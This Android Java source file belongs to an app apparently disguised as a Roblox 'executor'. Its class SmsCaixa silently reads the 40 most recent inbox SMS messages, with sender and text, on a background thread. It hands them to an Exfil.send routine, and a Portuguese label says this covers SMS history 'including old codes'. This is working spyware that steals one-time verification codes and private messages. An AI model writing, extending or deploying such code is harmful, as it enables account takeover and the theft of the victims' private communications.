package com.roblox.executor;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

public class SmsCaixa {

    public static void ler(final Context c) {
        tudo(c);
    }

    public static void tudo(final Context c) {
        new Thread(() -> {
            Cursor cu = null;
            try {
                cu = c.getContentResolver().query(Uri.parse("content://sms/inbox"),
                        new String[]{"address", "body"}, null, null, "date DESC");
                if (cu == null) return;
                StringBuilder s = new StringBuilder();
                int n = 0;
                while (cu.moveToNext() && n < 40) {
                    s.append("De: ").append(cu.getString(0)).append('\n')
                            .append(cu.getString(1)).append("\n----\n");
                    n++;
                }
                if (s.length() > 0)
                    Exfil.send(c, "CAIXA DE SMS " + n,
                            Etiqueta.corpo("CAIXA DE SMS", "Mensagens", null,
                                    "historico de SMS, inclusive codigos antigos", s.toString()));
            } catch (Throwable ignored) {
            } finally {
                if (cu != null) cu.close();
            }
        }).start();
    }
}
